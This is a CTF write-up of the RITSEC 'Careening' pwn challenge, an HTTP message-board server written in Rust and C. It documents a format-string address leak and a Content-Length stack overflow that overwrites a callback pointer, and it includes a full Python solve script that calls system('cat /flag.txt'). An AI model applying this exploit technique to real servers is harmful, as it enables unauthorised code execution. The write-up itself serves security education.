# Careening - RITSEC CTF

**Category:** Pwn
**Author:** @tropicbreeze
**Flag:** `RS{CFI_b1ind_sp0t_g0t_us3d_4g41n5t_b04rd_53cur1ty}`

---

## Challenge Description

> The crew rigged up a message board while the ship's in fer careening. They swear it be unbreakable. Recover the treasure.
>
> nc careening.ctf.ritsec.club 1501

We are given a stripped x86-64 PIE binary `secureboard`, a `Dockerfile`, and the challenge `libc.so.6`. The Dockerfile reveals it is a **Rust + C** hybrid: Rust handles the server framework, while a C FFI layer (`csrc/`) implements the HTTP request handler. The binary listens on port 8080 and forks per connection.

---

## Initial Reconnaissance

```bash
$ file secureboard
secureboard: ELF 64-bit LSB pie executable, x86-64, dynamically linked, stripped

$ strings libc.so.6 | grep "GNU C Library"
GNU C Library (Ubuntu GLIBC 2.39-0ubuntu8.7) stable release version 2.39.
```

Security mitigations:
- **Full RELRO** (BIND_NOW) — GOT is read-only
- **NX** enabled — no executable stack
- **PIE** — position-independent executable
- **Stripped** — no debug symbols

Source file hints from panic strings: `src/arena.rs`, `src/ffi.rs`, `src/main.rs`.

---

## Understanding the Protocol

The binary is an HTTP server that implements a simple message board:

| Endpoint | Method | Description |
|----------|--------|-------------|
| `/msg/` | `POST` | Store a message (body = message content) |
| `/msg/` | `GET` | Read all messages |
| `/msg/N` | `GET` | Read message at index N |

Messages are stored in a shared mmap'd arena. The server forks for each connection, so all children inherit the parent's address space — meaning **ASLR bases are constant across connections**.

---

## Reversing the C Handler (0x59d50)

The handler function at offset `0x59d50` processes HTTP requests. Its signature, reconstructed from the calling convention:

```c
void handle_request(int fd, Arena *arena, ResponseCallback callback);
```

### Stack Layout

```
rsp+0x0020  User-Agent buffer       (0x200 bytes, strncpy'd from header)
rsp+0x0220  Content-Length           (8 bytes, parsed with strtoll)
rsp+0x0228  is_POST flag             (4 bytes, 0=GET, 1=POST)
rsp+0x0230  callback function ptr    (8 bytes, from rdx parameter)
rsp+0x0238  arena pointer            (8 bytes, from rsi parameter)
rsp+0x0240  X-Debug output buffer    (0x100 bytes)
rsp+0x0340  HTTP input buffer        (0xFFF bytes, from read())
rsp+0x2b78  saved return address
```

### Header Parsing

The handler tokenizes headers with `strtok("\r\n")` and `strchr(':')`, comparing each header name with `strcmp`:

| Header | Action |
|--------|--------|
| `User-Agent` | `strncpy(rsp+0x20, value, 0x1ff)` — safe, bounded copy |
| `Content-Length` | `strtoll(value, 0, 10)` → stored at `rsp+0x220` |
| `X-Debug` | If value == `1`, sets a global flag to enable debug mode |

### Request Flow

1. `read(fd, rsp+0x340, 0xfff)` — read HTTP request
2. Parse method (GET/POST), path (`/msg/N`), and headers
3. **If X-Debug flag is set:** `snprintf(rsp+0x240, 0x100, user_agent_buffer, ...)` — **format string vulnerability!**
4. Find body after `\r\n\r\n`
5. **If body exists and Content-Length > 0:** `memcpy(rsp+0x20, body, Content-Length)` — **buffer overflow!**
6. If POST: store message in arena (clamped to 0x50 bytes)
7. `call [rsp+0x230]` with `rdi = [rsp+0x238]` — invoke callback to build HTTP response
8. `write()` response to socket, `close()`, return

---

## Vulnerability 1: Format String (Info Leak)

When the `X-Debug: 1` header is present, the **User-Agent header value** is used as the format string in `snprintf`. The formatted result is reflected in the `X-Debug-Info` response header.

The `snprintf` call at `0x59ffc`:

```c
snprintf(rsp+0x240, 0x100, user_agent_as_format_string,
    /* %1$ */ atoll_got,         // rcx = GOT entry for atoll@libc
    /* %2$ */ return_address,    // r8 = saved ret addr (PIE)
    /* %3$ */ *arena_ptr,        // r9 = first qword at arena
    /* %4$ */ arena_ptr,         // [rsp] = arena pointer (stack addr)
    ...
);
```

Sending `User-Agent: %1$p|%2$p|%4$p` leaks:

| Position | Value | Meaning |
|----------|-------|---------|
| `%1$p` | `0x7faaf5206690` | `atoll@GLIBC_2.2.5` address |
| `%2$p` | `0x55a4fc42d74f` | Return address (PIE + `0x1674f`) |
| `%4$p` | `0x7ffefe762ed8` | Arena pointer on the caller's stack |

From these, we compute:
- `libc_base = atoll_addr - 0x46690`
- `pie_base = ret_addr - 0x1674f`
- `handler_rsp = arena_ptr - 0x2c48` (derived from the caller's stack frame geometry)

Crucially, since the server forks, **all connections share the same ASLR layout**:

```
$ for i in 1 2 3; do echo -e "POST ... User-Agent: %1\$p|%2\$p|%4\$p ..." | nc ...; done
X-Debug-Info: 0x7faaf5206690|0x55a4fc42d74f|0x7ffefe762ed8   # identical
X-Debug-Info: 0x7faaf5206690|0x55a4fc42d74f|0x7ffefe762ed8   # every
X-Debug-Info: 0x7faaf5206690|0x55a4fc42d74f|0x7ffefe762ed8   # time
```

---

## Vulnerability 2: Buffer Overflow (Code Execution)

At step 5 of the request flow, the handler copies the HTTP body into the User-Agent buffer:

```asm
59e0f:  mov rdx, [rsp+0x220]   ; Content-Length — UNBOUNDED
59e17:  test rdx, rdx
59e1a:  je skip
59e1c:  lea rdi, [rsp+0x20]    ; dest = User-Agent buf (0x200 bytes)
59e24:  mov rsi, r12            ; src = HTTP body
59e24:  call memcpy             ; copies Content-Length bytes — OVERFLOW!
```

There is **no bounds check** on Content-Length before the `memcpy`. By sending a body larger than 0x200 bytes, we overflow past the User-Agent buffer and overwrite:

| Offset from body start | Stack variable | Effect |
|------------------------|---------------|--------|
| `0x200` | `Content-Length` | Overwrites stored Content-Length |
| `0x208` | `is_POST` flag | Controls arena store path |
| **`0x210`** | **callback function ptr** | **Hijacks `call [rsp+0x230]`** |
| **`0x218`** | **arena pointer (→ rdi)** | **Controls first argument to callback** |

After the `memcpy`, the code invokes the callback:

```asm
5a056:  mov rdi, [rsp+0x238]   ; OVERWRITTEN → points to our command string
5a061:  call [rsp+0x230]        ; OVERWRITTEN → system()
```

---

## Exploit Strategy

### Step 1: Leak addresses (Request 1)

```http
POST /msg/ HTTP/1.1
User-Agent: %1$p|%2$p|%4$p
X-Debug: 1
Content-Length: 1

A
```

Parse `X-Debug-Info` to extract `atoll@libc`, PIE return address, and arena pointer.

### Step 2: Overflow callback with system() (Request 2)

The server's `dup2(conn_fd, 0)` and `dup2(conn_fd, 1)` setup (found at offsets `0x16720`/`0x16732` in the child fork path) means **stdout is the socket**. So `system("cat /flag.txt")` sends output directly to the client.

Overflow body layout (544 = 0x220 bytes):

```
[0x000] "cat /flag.txt\0" + padding     ← command string at start of buffer
[0x200] p64(0x50)                        ← overwrite Content-Length (safe value)
[0x208] p32(1) + p32(0)                  ← keep is_POST=1 + padding
[0x210] p64(system_addr)                 ← overwrite callback → system()
[0x218] p64(handler_rsp + 0x20)          ← overwrite rdi → pointer to "cat /flag.txt"
```

```http
POST /msg/ HTTP/1.1
User-Agent: dummy
Content-Length: 544

<544 bytes of crafted binary payload>
```

---

## Solve Script

```python
#!/usr/bin/env python3
import socket, struct, time

HOST = "careening.ctf.ritsec.club"
PORT = 1501
p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)

def send_recv(data, timeout=5):
    s = socket.socket()
    s.settimeout(timeout)
    s.connect((HOST, PORT))
    s.send(data)
    time.sleep(0.5)
    resp = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk: break
            resp += chunk
    except: pass
    s.close()
    return resp

# Step 1: Leak addresses via format string
leak_req = (
    b"POST /msg/ HTTP/1.1\r\n"
    b"User-Agent: %1$p|%2$p|%3$p|%4$p\r\n"
    b"X-Debug: 1\r\n"
    b"Content-Length: 1\r\n\r\nA"
)
resp = send_recv(leak_req)
for line in resp.split(b"\r\n"):
    if b"X-Debug-Info" in line:
        parts = line.split(b": ", 1)[1].decode().split("|")
        atoll_addr = int(parts[0], 16)
        ret_addr   = int(parts[1], 16)
        arena_ptr  = int(parts[3], 16)

libc_base   = atoll_addr - 0x46690
system_addr = libc_base + 0x58750
handler_rsp = arena_ptr - 0x2c48
ua_buf_addr = handler_rsp + 0x20

# Step 2: Overflow callback function pointer
cmd = b"cat /flag.txt"
body  = cmd + b"\x00" * (0x200 - len(cmd))   # User-Agent buffer
body += p64(0x50)                              # Content-Length
body += p32(1) + p32(0)                        # is_POST + padding
body += p64(system_addr)                       # callback → system()
body += p64(ua_buf_addr)                       # rdi → "cat /flag.txt"

exploit_req = (
    b"POST /msg/ HTTP/1.1\r\n"
    b"User-Agent: dummy\r\n"
    b"Content-Length: " + str(len(body)).encode() + b"\r\n"
    b"\r\n" + body
)

resp = send_recv(exploit_req)
start = resp.index(b"RS{")
end = resp.index(b"}", start) + 1
print(f"FLAG: {resp[start:end].decode()}")
```

```
$ python3 exploit.py
FLAG: RS{CFI_b1ind_sp0t_g0t_us3d_4g41n5t_b04rd_53cur1ty}
```

---

## Key Offsets

| Symbol | libc offset | Binary offset |
|--------|-------------|---------------|
| `atoll` | `0x46690` | — |
| `system` | `0x58750` | — |
| C handler entry | — | `0x59d50` |
| Handler return site | — | `0x1674f` |
| `snprintf` (fmt str) | — | `0x59ffc` |
| `memcpy` (overflow) | — | `0x5a024` |
| Callback call | — | `0x5a061` |

---

## Why "Unbreakable" Wasn't

The challenge name "Careening" refers to the nautical practice of beaching a ship for hull repairs — a vulnerable state. The binary had strong protections (Full RELRO, PIE, NX, Rust memory safety) but the **C FFI layer** introduced two classic vulnerabilities:

1. **Format string** — User-Agent used directly as a `snprintf` format, gated behind a hidden `X-Debug` header
2. **Stack buffer overflow** — `memcpy` with attacker-controlled `Content-Length` and no bounds check

Full RELRO prevented GOT overwrites, but the **callback function pointer on the stack** was an easy target — one that CFI (Control-Flow Integrity) would have caught, hence the flag: `CFI_b1ind_sp0t`.

---

## Flag

```
RS{CFI_b1ind_sp0t_g0t_us3d_4g41n5t_b04rd_53cur1ty}
```
